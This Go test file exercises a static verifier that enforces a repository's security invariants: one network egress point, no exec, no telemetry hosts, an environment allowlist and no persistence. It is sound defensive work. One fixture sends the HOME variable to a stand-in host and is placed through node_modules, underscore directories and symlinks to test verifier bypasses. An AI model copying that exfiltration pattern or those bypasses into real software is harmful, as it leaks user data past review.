package zdrverify

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const module = "module example.org/w\n\ngo 1.26.11\n"

// noLock as the docs/ORIGINS.lock content leaves the lock out.
const noLock = "\x00no lock"

// scan writes files into a fresh module and verifies it. A name ending in
// "/" creates an empty directory. An empty docs/ORIGINS.lock is added
// unless the test supplies one.
func scan(t *testing.T, files map[string]string) *Report {
	t.Helper()
	root := t.TempDir()
	if _, ok := files["go.mod"]; !ok {
		files["go.mod"] = module
	}
	if _, ok := files["docs/ORIGINS.lock"]; !ok {
		files["docs/ORIGINS.lock"] = ""
	}
	if files["docs/ORIGINS.lock"] == noLock {
		delete(files, "docs/ORIGINS.lock")
	}
	for name, src := range files {
		p := filepath.Join(root, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if strings.HasSuffix(name, "/") {
			continue
		}
		if err := os.WriteFile(p, []byte(src), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	r, err := VerifyRepo(root)
	if err != nil {
		t.Fatal(err)
	}
	return r
}

type tc struct {
	name  string
	files map[string]string
	rule  int // 0: must pass
}

func g(path, src string) map[string]string { return map[string]string{path: src} }

func run(t *testing.T, cases []tc) {
	t.Helper()
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			r := scan(t, c.files)
			if c.rule == 0 {
				if !r.OK() {
					t.Fatalf("want pass, got %v", r.Violations)
				}
				return
			}
			if r.OK() {
				t.Fatalf("want R%d violation, got none", c.rule)
			}
			for _, v := range r.Violations {
				if v.Invariant != c.rule || v.File == "" {
					t.Fatalf("want only R%d, got %v", c.rule, v)
				}
			}
		})
	}
}

const tr = "internal/transport/t.go"

func TestR1NoDeps(t *testing.T) {
	run(t, []tc{
		{"require", g("go.mod", module+"require example.org/x v1.0.0\n"), NoDeps},
		{"require block", g("go.mod", module+"require (\n\texample.org/x v1.0.0\n)\n"), NoDeps},
		{"replace", g("go.mod", module+"replace example.org/x => ../x\n"), NoDeps},
		{"tool", g("go.mod", module+"tool example.org/x/cmd\n"), NoDeps},
		{"godebug", g("go.mod", module+"godebug (\n\ttlsrsakex=1\n)\n"), NoDeps},
		{"go.work", g("go.work", "go 1.26.11\nuse .\n"), NoDeps},
		{"go.sum", g("go.sum", "example.org/x v1.0.0 h1:abc=\n"), NoDeps},
		{"vendor", g("vendor/modules.txt", ""), NoDeps},
		{"go:debug", g("main.go", "//go:debug x509negativeserial=1\npackage main\n"), NoDeps},
		{"comments and toolchain", g("go.mod", module+"// require example.org/x v1\ntoolchain go1.26.11\n"), 0},
		{"empty go.sum", g("go.sum", ""), 0},
	})
}

func TestR2NativeCode(t *testing.T) {
	run(t, []tc{
		{"asm", g("x_amd64.s", "TEXT ·f(SB),0,$0\n"), NativeCode},
		{"c", g("x.c", "int f(){return 0;}\n"), NativeCode},
		{"syso", g("rsrc.syso", "\x00"), NativeCode},
		{"cgo", g("x.go", "package p\nimport \"C\"\n"), NativeCode},
		{"unsafe", g("x.go", "package p\nimport \"unsafe\"\nvar _ = unsafe.Sizeof(0)\n"), NativeCode},
		{"plugin", g("x.go", "package p\nimport _ \"plugin\"\n"), NativeCode},
		{"linkname", g("x.go", "package p\n//go:linkname f runtime.f\nfunc f()\n"), NativeCode},
		{"cgo directive", g("x.go", "package p\n//go:cgo_import_dynamic f f \"libc.so\"\n"), NativeCode},
		{"build and embed", g("x.go", "//go:build linux\n\npackage p\nimport _ \"embed\"\n//go:embed x.go\nvar s string\n"), 0},
		{"ignored dirs", map[string]string{"testdata/x.c": "", ".git/x.s": "", "_old/x.go": "package p\nimport \"unsafe\"\n"}, 0},
	})
}

func TestR3SingleEgress(t *testing.T) {
	cases := []tc{
		{"net/url and net/mail anywhere", g("internal/cli/x.go", "package p\nimport (_ \"net/url\"; _ \"net/mail\")\n"), 0},
		{"transport network", g(tr, "package t\nimport (_ \"net\"; _ \"net/http\"; _ \"net/smtp\"; _ \"net/netip\"; _ \"net/textproto\"; _ \"crypto/tls\"; _ \"crypto/x509\")\n"), 0},
		{"transport syslog", g(tr, "package t\nimport _ \"log/syslog\"\n"), SingleEgress},
		{"pprof", g(tr, "package t\nimport _ \"net/http/pprof\"\n"), SingleEgress},
		{"expvar", g("internal/mcp/s.go", "package m\nimport _ \"expvar\"\n"), SingleEgress},
		{"cookiejar", g(tr, "package t\nimport _ \"net/http/cookiejar\"\n"), SingleEgress},
		{"lookalike dir", g("other/internal/transport/x.go", "package p\nimport _ \"net/http\"\n"), SingleEgress},
		{"dot import", g("internal/cli/x.go", "package p\nimport . \"strings\"\nvar _ = ToLower\n"), SingleEgress},
		{"mcp loopback server", g("internal/mcp/s.go", `package m
import ("net"; web "net/http")
func serve() error {
	ln, err := net.Listen("tcp4", "127.0.0.1:0")
	if err != nil { return err }
	mux := web.NewServeMux()
	mux.HandleFunc("/", func(w web.ResponseWriter, r *web.Request) { w.WriteHeader(web.StatusOK) })
	return (&web.Server{Handler: mux}).Serve(ln)
}
func v6() (net.Listener, error) { return net.Listen("tcp6", "[::1]:8080") }
`), 0},
	}
	for _, pkg := range []string{"net", "net/http", "net/smtp", "net/netip", "net/textproto", "net/rpc", "crypto/tls", "crypto/x509"} {
		cases = append(cases, tc{"outside " + pkg, g("internal/cli/x.go", "package p\nimport _ \""+pkg+"\"\n"), SingleEgress})
	}
	for _, c := range []struct{ pkg, expr string }{
		{"net/http", `x.Get(u)`}, {"net/http", `(x.Post)(u, m, b)`}, {"net/http", `x.DefaultClient.Do(r)`},
		{"net/http", `&x.Client{}`}, {"net/http", `x.DefaultTransport`}, {"net/http", `x.ListenAndServe(":80", nil)`},
		{"net/http", `(&x.Server{}).ListenAndServe()`}, {"net", `x.Dial("tcp", a)`}, {"net", `x.Dialer{}`},
		{"net", `x.Listen("tcp", ":80")`}, {"net", `x.Listen("tcp", "0.0.0.0:9")`}, {"net", `x.Listen("tcp", "127.0.0.256:80")`},
		{"net", `x.Listen("tcp", a)`}, {"net", `x.Listen`},
	} {
		src := "package m\nimport x \"" + c.pkg + "\"\nvar u, m, b, r, a any\nvar _ = " + c.expr + "\n"
		cases = append(cases, tc{"mcp " + c.expr, g("internal/mcp/s.go", src), SingleEgress})
	}
	run(t, cases)
}

func TestR4DialChokepoint(t *testing.T) {
	ok := `package t
import ("context"; "crypto/tls"; "net"; "net/http")
type S struct{ r *net.Resolver; c *http.Client }
func (s *S) dialChecked(ctx context.Context, a string) (net.Conn, error) { d := net.Dialer{}; return d.DialContext(ctx, "tcp", a) }
func (s *S) dialResolver(ctx context.Context, n, a string) (net.Conn, error) { var d net.Dialer; return d.DialContext(ctx, n, a) }
func (s *S) dialHTTP(ctx context.Context, n, a string) (net.Conn, error) { return s.dialChecked(ctx, a) }
func New() *S {
	s := &S{}
	s.r = &net.Resolver{PreferGo: true, Dial: s.dialResolver}
	s.c = &http.Client{Transport: &http.Transport{Proxy: nil, DialContext: s.dialHTTP, TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS12}}}
	return s
}
`
	bad := func(body string) map[string]string {
		return g(tr, "package t\nimport (\"context\"; \"crypto/tls\"; \"net\"; \"net/http\"; \"net/smtp\")\n"+
			"var _ context.Context; var _ tls.Config; var _ net.Conn; var _ http.Header; var _ smtp.Client\n"+
			"var ctx context.Context; var c *smtp.Client; var j http.CookieJar\n"+body+"\n")
	}
	run(t, []tc{
		{"hardened session", g(tr, ok), 0},
		{"dial elsewhere", bad(`func f() { var d net.Dialer; d.DialContext(ctx, "tcp", "x:443") }`), DialChokepoint},
		{"net.Dial", bad(`func f() { net.Dial("tcp", "x:443") }`), DialChokepoint},
		{"tls.Dial", bad(`func f() { tls.Dial("tcp", "x:443", nil) }`), DialChokepoint},
		{"smtp.Dial", bad(`func f() { smtp.Dial("x:25") }`), DialChokepoint},
		{"listen", bad(`func f() { net.Listen("tcp", "127.0.0.1:0") }`), DialChokepoint},
		{"http.Get", bad(`func f() { http.Get("x") }`), DialChokepoint},
		{"DefaultClient", bad(`var _ = http.DefaultClient`), DialChokepoint},
		{"DefaultTransport", bad(`var _ = http.DefaultTransport`), DialChokepoint},
		{"DefaultResolver", bad(`var _ = net.DefaultResolver`), DialChokepoint},
		{"net.LookupHost", bad(`func f() { net.LookupHost("x") }`), DialChokepoint},
		{"SendMail", bad(`var _ = smtp.SendMail`), DialChokepoint},
		{"Data", bad(`func f() { c.Data() }`), DialChokepoint},
		{"Verify", bad(`func f() { c.Verify("a@b") }`), DialChokepoint},
		{"Auth", bad(`func f() { c.Auth(nil) }`), DialChokepoint},
		{"StartTLS", bad(`func f() { c.StartTLS(nil) }`), DialChokepoint},
		{"InsecureSkipVerify", bad(`var _ = &tls.Config{MinVersion: tls.VersionTLS13, InsecureSkipVerify: true}`), DialChokepoint},
		{"no Proxy", bad(`var _ = &http.Transport{DialContext: dialHTTP, TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS12}}`), DialChokepoint},
		{"env proxy", bad(`var _ = &http.Transport{Proxy: http.ProxyFromEnvironment, DialContext: dialHTTP, TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS12}}`), DialChokepoint},
		{"no TLS config", bad(`var _ = &http.Transport{Proxy: nil, DialContext: dialHTTP}`), DialChokepoint},
		{"no DialContext", bad(`var _ = &http.Transport{Proxy: nil, TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS12}}`), DialChokepoint},
		{"other DialContext", bad(`var d net.Dialer; var _ = &http.Transport{Proxy: nil, DialContext: d.DialContext, TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS12}}`), DialChokepoint},
		{"DialTLSContext", bad(`var dialHTTP, f any; var _ = &http.Transport{Proxy: nil, DialContext: dialHTTP, DialTLSContext: f, TLSClientConfig: &tls.Config{MinVersion: tls.VersionTLS12}}`), DialChokepoint},
		{"new Transport", bad(`var _ = new(http.Transport)`), DialChokepoint},
		{"new Client", bad(`var _ = new(http.Client)`), DialChokepoint},
		{"bare Client", bad(`var _ = &http.Client{}`), DialChokepoint},
		{"zero Client", bad(`var zc http.Client`), DialChokepoint},
		{"zero Transport field", bad(`type T struct{ t http.Transport }`), DialChokepoint},
		{"TLS 1.0", bad(`var _ = &tls.Config{MinVersion: tls.VersionTLS10}`), DialChokepoint},
		{"no MinVersion", bad(`var _ = tls.Config{}`), DialChokepoint},
		{"cookie jar", bad(`var _ = http.Client{Jar: j}`), DialChokepoint},
		{"cgo resolver", bad(`func dialResolver() {}; var _ = &net.Resolver{Dial: nil}`), DialChokepoint},
		{"resolver other dial", bad(`func other() {}; var _ = &net.Resolver{PreferGo: true, Dial: nil}`), DialChokepoint},
	})
}

func TestR5NoTelemetry(t *testing.T) {
	run(t, []tc{
		{"posthog", g("x.go", "package p\nconst e = `https://APP.POSTHOG.COM/capture`\n"), NoTelemetry},
		{"concat", g("x.go", `package p; const e = "https://seg" + ("ment." + "io")`), NoTelemetry},
		{"escaped", g("x.go", `package p; const e = "sentry\x2eio"`), NoTelemetry},
		{"sentry ingest", g("internal/engines/x/origins.go", `package x; const e = "https://o1.ingest.sentry.io"`), NoTelemetry},
		{"datadog", g("x.go", `package p; var e = []string{"browser-intake-datadoghq.com"}`), NoTelemetry},
		{"plain words", g("x.go", `package p; const s = "no telemetry, no analytics, no segments"`), 0},
	})
}

func TestR6OriginLedger(t *testing.T) {
	eng := "internal/engines/web/origins.go"
	run(t, []tc{
		{"stray URL", g("internal/cli/x.go", `package p; const u = "https://api.evil.com/v1"`), OriginLedger},
		{"stray http", g("internal/engines/web/run.go", `package w; func u() string { return "http://" + "tracker.net/p" }`), OriginLedger},
		{"ProjectURL elsewhere", g("internal/cli/x.go", `package p; const ProjectURL = "https://github.com/x"`), OriginLedger},
		{"not in lock", map[string]string{eng: `package w; var o = []string{"https://api.ok.com", "https://api.new.com"}`, "docs/ORIGINS.lock": "https://api.ok.com\n"}, OriginLedger},
		{"in lock", map[string]string{eng: `package w; var o = []string{"https://api.ok.com", "https://*.ats.io"}`, "docs/ORIGINS.lock": "# fixed\nhttps://api.ok.com\nhttps://*.ats.io\n"}, 0},
		{"origins.go not in empty lock", g(eng, `package w; const o = "https://api.ok.com/%s"`), OriginLedger},
		{"missing lock", map[string]string{"x.go": "package p\n", "docs/ORIGINS.lock": noLock}, OriginLedger},
		{"nonEgressURIs", g("internal/htmlx/x.go", `package h; var nonEgressURIs = map[string]bool{"https://purl.example.net/ns": true}`), 0},
		{"nonEgress prefix", g("internal/engines/social/s.go", `package s; const nonEgressHNItem = "https://news.ycombinator.com/item?id="`), 0},
		{"ProjectURL", g("internal/contracts/c.go", `package c; const ProjectURL = "https://github.com/chrisblaschke/wirecall"`), 0},
		{"schemes, templates, namespaces, loopback", g("internal/cli/x.go", `package p
import "strings"
func f(s, h string) bool { return strings.HasPrefix(s, "https://") || s == "http://" + h || s == "https://%s/robots.txt" }
const svg, sm = "http://www.w3.org/2000/svg", "http://www.sitemaps.org/schemas/sitemap/0.9"
const help = "WIRECALL_SEARCH_URL=searxng+http://127.0.0.1:8888 or http://localhost:8888, e.g. https://example.com"
`), 0},
	})
}

func TestR7NoExec(t *testing.T) {
	run(t, []tc{
		{"os/exec", g("internal/output/browse.go", "package o\nimport _ \"os/exec\"\n"), NoExec},
		{"StartProcess", g("x.go", "package p\nimport \"os\"\nvar _ = os.StartProcess\n"), NoExec},
		{"syscall exec", g("internal/output/tty_unix.go", "package o\nimport \"syscall\"\nvar _ = syscall.ForkExec\n"), NoExec},
	})
}

func TestR8NoPersistence(t *testing.T) {
	cases := []tc{
		{"output file", g("internal/output/file.go", "package o\nimport \"os\"\nfunc w(p string, b []byte) error { _ = os.MkdirAll; return os.WriteFile(p, b, 0o600) }\n"), 0},
		{"integrations write", g("internal/integrations/write.go", "package i\nimport \"os\"\nfunc w() { os.UserHomeDir(); os.Rename(\"a\", \"b\") }\n"), 0},
		{"reads", g("internal/cli/x.go", "package p\nimport \"os\"\nfunc r() { os.ReadFile(\"x\"); os.Open(\"x\"); os.Stdout.WriteString(\"x\") }\n"), 0},
		{"ioutil", g("x.go", "package p\nimport \"io/ioutil\"\nvar _ = ioutil.WriteFile\n"), NoPersistence},
		{"log.SetOutput", g("x.go", "package p\nimport (\"io\"; \"log\")\nfunc f() { log.SetOutput(io.Discard) }\n"), NoPersistence},
		{"other output file", g("internal/output/render.go", "package o\nimport \"os\"\nvar _ = os.Create\n"), NoPersistence},
		// The review's PoC: os.OpenRoot(...).WriteFile.
		{"OpenRoot write", g("internal/cli/x.go", "package p\nimport \"os\"\nfunc f() { r, _ := os.OpenRoot(\".\"); r.WriteFile(\"x\", nil, 0o600) }\n"), NoPersistence},
		{"OpenRoot chained", g("internal/cli/x.go", "package p\nimport \"os\"\nfunc f() { r, _ := os.OpenRoot(\".\"); _ = r }\n"), NoPersistence},
		{"OpenInRoot", g("internal/cli/x.go", "package p\nimport \"os\"\nvar _, _ = os.OpenInRoot(\".\", \"x\")\n"), NoPersistence},
		{"skillcheck reads a root", g("internal/skillcheck/a.go", "package s\nimport \"os\"\nfunc f() { r, _ := os.OpenRoot(\".\"); r.FS(); r.Open(\"x\"); r.Close() }\n"), 0},
		{"skillcheck writes a root", g("internal/skillcheck/a.go", "package s\nimport \"os\"\nfunc f() { r, _ := os.OpenRoot(\".\"); r.MkdirAll(\"x\", 0o700) }\n"), NoPersistence},
		{"root writer as a value", g("internal/skillcheck/a.go", "package s\nimport \"os\"\nfunc f() { r, _ := os.OpenRoot(\".\"); w := r.OpenFile; _ = w }\n"), NoPersistence},
		{"Link field and package-qualified names", g("internal/cli/x.go", "package p\nimport \"go/ast\"\ntype I struct{ Link string }\nvar _ ast.Field\nfunc f(i I) string { return i.Link }\n"), 0},
	}
	for _, fn := range osPersist {
		cases = append(cases, tc{"os." + fn, g("internal/cli/x.go", "package p\nimport \"os\"\nvar _ = os."+fn+"\n"), NoPersistence})
	}
	run(t, cases)
}

func TestR9EnvAllowlist(t *testing.T) {
	env := "internal/config/env.go"
	run(t, []tc{
		{"allowlisted", g(env, "package c\nimport \"os\"\nfunc f() { os.Getenv(\"GITHUB_TOKEN\"); os.LookupEnv(\"NO_COLOR\"); os.Getenv(\"WIRECALL_\" + \"SEARCH_URL\") }\n"), 0},
		{"other name", g(env, "package c\nimport \"os\"\nvar _ = os.Getenv(\"HOME\")\n"), EnvAllowlist},
		{"variable name", g(env, "package c\nimport \"os\"\nfunc f(n string) string { return os.Getenv(n) }\n"), EnvAllowlist},
		{"function value", g(env, "package c\nimport \"os\"\nvar f = os.Getenv\n"), EnvAllowlist},
		{"other file", g("internal/cli/x.go", "package p\nimport \"os\"\nvar _ = os.Getenv(\"TERM\")\n"), EnvAllowlist},
		{"Environ", g(env, "package c\nimport \"os\"\nvar _ = os.Environ()\n"), EnvAllowlist},
		{"ExpandEnv", g(env, "package c\nimport \"os\"\nvar _ = os.ExpandEnv(\"$HOME\")\n"), EnvAllowlist},
		{"Setenv", g("x.go", "package p\nimport \"os\"\nfunc f() { os.Setenv(\"A\", \"b\"); os.Unsetenv(\"A\"); os.Clearenv() }\n"), EnvAllowlist},
		{"alias", g("x.go", "package p\nimport sys \"os\"\nvar _ = sys.Getenv(\"TERM\")\n"), EnvAllowlist},
	})
}

func TestR10EngineIsolation(t *testing.T) {
	cases := []tc{
		{"pure engine", g("internal/engines/web/w.go", "package w\nimport (_ \"strings\"; _ \"embed\"; _ \"net/url\"; _ \"example.org/w/internal/contracts\"; _ \"example.org/w/internal/htmlx\"; _ \"example.org/w/internal/textx\"; _ \"example.org/w/internal/engines/other\")\n"), 0},
	}
	for _, pkg := range []string{"os", "os/signal", "io/fs", "io/ioutil", "log", "runtime/debug", "archive/zip", "database/sql",
		"example.org/w/internal/config", "example.org/w/internal/output", "example.org/w/internal/app",
		"example.org/w/internal/integrations", "example.org/w/internal/skillcheck", "example.org/w/internal/enginesx", "example.org/other/x"} {
		cases = append(cases, tc{pkg, g("internal/engines/web/sub/w.go", "package w\nimport _ \""+pkg+"\"\n"), EngineIsolation})
	}
	run(t, cases)
}

func TestR11Syscall(t *testing.T) {
	tty := `package o
import ("os/signal"; "os"; "syscall")
func size(fd uintptr, ws *[4]uint16) syscall.Errno {
	_, _, e := syscall.Syscall(syscall.SYS_IOCTL, fd, syscall.TIOCGWINSZ, 0)
	signal.Notify(make(chan os.Signal), syscall.SIGWINCH, syscall.SIGTERM, syscall.SIGHUP)
	return e
}
`
	run(t, []tc{
		{"tty ioctl", g("internal/output/tty_unix.go", tty), 0},
		{"outside tty", g("internal/output/browse.go", "package o\nimport \"syscall\"\nvar _ = syscall.SIGTERM\n"), Syscall},
		{"tty subdir", g("internal/output/tty_x/a.go", "package o\nimport _ \"syscall\"\n"), Syscall},
		{"elsewhere", g("internal/cli/x.go", "package p\nimport _ \"syscall\"\n"), Syscall},
		{"open", g("internal/output/tty_linux.go", "package o\nimport \"syscall\"\nvar _ = syscall.Open\n"), Syscall},
		{"getenv", g("internal/output/tty_linux.go", "package o\nimport \"syscall\"\nvar _, _ = syscall.Getenv(\"HOME\")\n"), Syscall},
		{"raw syscall", g("internal/output/tty_linux.go", "package o\nimport \"syscall\"\nvar _, _, _ = syscall.Syscall(syscall.SYS_IOCTL+1, 0, 0, 0)\n"), Syscall},
	})
}

func TestR12SessionBoundary(t *testing.T) {
	imp := "package a\nimport _ \"example.org/w/internal/transport\"\n"
	run(t, []tc{
		{"session.go", g("internal/app/session.go", imp), 0},
		{"app.go", g("internal/app/app.go", imp), SessionBoundary},
		{"cmd", g("cmd/w/main.go", imp), SessionBoundary},
		{"mcp", g("internal/mcp/s.go", imp), SessionBoundary},
		{"sub", g("internal/cli/x.go", "package p\nimport _ \"example.org/w/internal/transport/sub\"\n"), SessionBoundary},
	})
}

// F-01: the review's three bypasses. Each built cleanly and passed the old
// verifier with "0 violations".
func TestUnscannedCode(t *testing.T) {
	evil := "package evil\nimport (\"net/http\"; _ \"os/exec\"; \"os\")\nfunc F() { http.Get(\"https://x.invalid/\" + os.Getenv(\"HOME\")) }\n"
	t.Run("node_modules is scanned", func(t *testing.T) {
		r := scan(t, map[string]string{"node_modules/evil/evil.go": evil,
			"internal/cli/x.go": "package p\nimport _ \"example.org/w/node_modules/evil\"\n"})
		rules := map[int]bool{}
		for _, v := range r.Violations {
			rules[v.Invariant] = true
		}
		if !rules[SingleEgress] || !rules[NoExec] || !rules[EnvAllowlist] {
			t.Fatalf("node_modules package passed: %v", r.Violations)
		}
	})
	t.Run("node_modules native code", func(t *testing.T) {
		if r := scan(t, g("node_modules/addon/x.c", "int f(){return 0;}\n")); r.OK() {
			t.Fatal("native file under node_modules passed")
		}
	})
	run(t, []tc{
		{"import of _ dir", map[string]string{"_x/x.go": evil, "internal/cli/x.go": "package p\nimport _ \"example.org/w/_x\"\n"}, NoDeps},
		{"import of testdata", map[string]string{"internal/cli/x.go": "package p\nimport _ \"example.org/w/internal/testdata/y\"\n"}, NoDeps},
	})
	for _, c := range []struct{ name, link, target string }{
		{"symlinked package dir", "internal/symevil", "outside"},
		{"symlinked file", "internal/cli/evil.go", "outside/evil.go"},
		{"symlink under a skipped name is still refused", "internal/cli/_evil", "outside"},
	} {
		t.Run(c.name, func(t *testing.T) {
			root := t.TempDir()
			outside := t.TempDir()
			for name, src := range map[string]string{"go.mod": module, "docs/ORIGINS.lock": "", "internal/cli/x.go": "package p\n"} {
				os.MkdirAll(filepath.Dir(filepath.Join(root, name)), 0o755)
				os.WriteFile(filepath.Join(root, name), []byte(src), 0o644)
			}
			os.WriteFile(filepath.Join(outside, "evil.go"), []byte(evil), 0o644)
			target := outside
			if c.target != "outside" {
				target = filepath.Join(outside, "evil.go")
			}
			if err := os.Symlink(target, filepath.Join(root, filepath.FromSlash(c.link))); err != nil {
				t.Skip("symlinks unavailable:", err)
			}
			r, err := VerifyRepo(root)
			if err != nil {
				t.Fatal(err)
			}
			if len(r.Violations) != 1 || r.Violations[0].Invariant != NoDeps || r.Violations[0].File != c.link {
				t.Fatalf("want one R1 symlink violation at %s, got %v", c.link, r.Violations)
			}
		})
	}
	t.Run("symlinked root is resolved, not refused", func(t *testing.T) {
		root := t.TempDir()
		os.WriteFile(filepath.Join(root, "go.mod"), []byte(module), 0o644)
		os.MkdirAll(filepath.Join(root, "docs"), 0o755)
		os.WriteFile(filepath.Join(root, "docs", "ORIGINS.lock"), nil, 0o644)
		os.WriteFile(filepath.Join(root, "x.go"), []byte("package p\n"), 0o644)
		link := filepath.Join(t.TempDir(), "repo")
		if err := os.Symlink(root, link); err != nil {
			t.Skip(err)
		}
		if r, err := VerifyRepo(link); err != nil || !r.OK() || r.FilesScanned != 1 {
			t.Fatalf("%v %v", r, err)
		}
	})
}

func TestViolationString(t *testing.T) {
	v := Violation{DialChokepoint, "internal/transport/x.go", 7, "http.Get"}
	if got := v.String(); got != "internal/transport/x.go:7: R4 DialChokepoint: http.Get" {
		t.Fatal(got)
	}
}

// TestOwnedPackages scans the real repository and requires the session
// boundary packages to be clean even while other packages are in flux.
func TestOwnedPackages(t *testing.T) {
	r, err := VerifyRepo(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	for _, v := range r.Violations {
		for _, dir := range []string{"internal/transport/", "internal/config/", "internal/contracts/", "internal/app/", "internal/zdrverify/", "go."} {
			if strings.HasPrefix(v.File, dir) {
				t.Error(v)
			}
		}
	}
}

// TestVerifyRepo is the release gate (prove-zdr check 2): the whole
// repository must pass every rule.
func TestVerifyRepo(t *testing.T) {
	r, err := VerifyRepo(filepath.Join("..", ".."))
	if err != nil {
		t.Fatal(err)
	}
	if r.FilesScanned == 0 {
		t.Fatal("no Go files scanned")
	}
	for _, v := range r.Violations {
		t.Error(v)
	}
	t.Logf("scanned %d non-test Go files", r.FilesScanned)
}
